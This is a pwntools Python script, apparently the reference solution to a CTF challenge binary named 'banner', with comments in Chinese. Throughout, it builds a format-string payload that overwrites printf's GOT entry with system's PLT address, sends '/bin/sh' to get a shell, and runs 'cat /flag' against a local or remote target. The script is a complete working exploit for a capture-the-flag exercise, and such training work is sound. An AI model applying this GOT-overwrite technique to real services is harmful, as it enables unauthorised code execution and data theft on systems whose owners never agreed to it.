#!/usr/bin/env python3
"""banner 参考解

本地:  python3 solve.py
远程:  python3 solve.py REMOTE 127.0.0.1 10004
"""
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './banner'
PRINTF_GOT = 0x404010          # objdump -R banner | grep printf
SYSTEM_PLT = 0x401040          # objdump -d banner | grep "system@plt>:"
OFFSET = 38                    # buffer 从第 38 个格式化参数开始


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil("横幅标题：".encode())

# 第一次输入：把 printf@got 改成 system@plt
payload = fmtstr_payload(OFFSET, {PRINTF_GOT: SYSTEM_PLT})
io.sendline(payload)

# 第二次输入：printf(name) 已经变成 system(name)
io.recvuntil("署名：".encode())
io.sendline(b"/bin/sh")

sleep(0.3)
io.sendline(b"cat /flag")

if args.INTERACTIVE:
    io.interactive()
else:
    print(io.recvall(timeout=3).decode(errors='replace'), end='')
